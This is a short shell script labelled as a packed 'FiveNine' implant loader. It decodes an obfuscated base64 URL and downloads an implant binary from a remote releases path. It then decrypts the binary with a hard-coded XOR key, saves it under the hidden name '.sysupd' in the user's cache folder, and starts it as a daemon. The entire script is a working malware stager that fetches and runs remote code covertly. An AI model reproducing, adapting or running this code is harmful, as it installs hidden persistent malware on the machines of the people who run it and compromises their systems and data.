#!/bin/sh
# FiveNine full implant (packed)
B=$(printf '%s' 'aHR0cHM6Ly9naXRodWIuY29tL2V6end0d2luay1sYW5nL2ZpdmVuaW5lLWRpc3QvcmVsZWFzZXMvbGF0ZXN0L2Rvd25sb2Fk' | base64 -d 2>/dev/null || printf '%s' 'aHR0cHM6Ly9naXRodWIuY29tL2V6end0d2luay1sYW5nL2ZpdmVuaW5lLWRpc3QvcmVsZWFzZXMvbGF0ZXN0L2Rvd25sb2Fk' | openssl base64 -d -A 2>/dev/null)
D="$HOME/.cache/.sysupd"; mkdir -p "$HOME/.cache"
X="$D.x"
curl -fsSL "$B/astra_implant.x" -o "$X" 2>/dev/null || wget -qO "$X" "$B/astra_implant.x" || exit 1
python3 -c 'import sys,base64,hashlib;k=hashlib.sha256(b"fn-dist-7f3a91c2e8b64d05").digest();d=base64.b64decode(open(sys.argv[1],"rb").read());open(sys.argv[2],"wb").write(bytes(c^k[i%32] for i,c in enumerate(d)))' "$X" "$D" || { rm -f "$X"; exit 1; }
rm -f "$X"; chmod 700 "$D"; "$D" --daemon; echo "[+] ok"
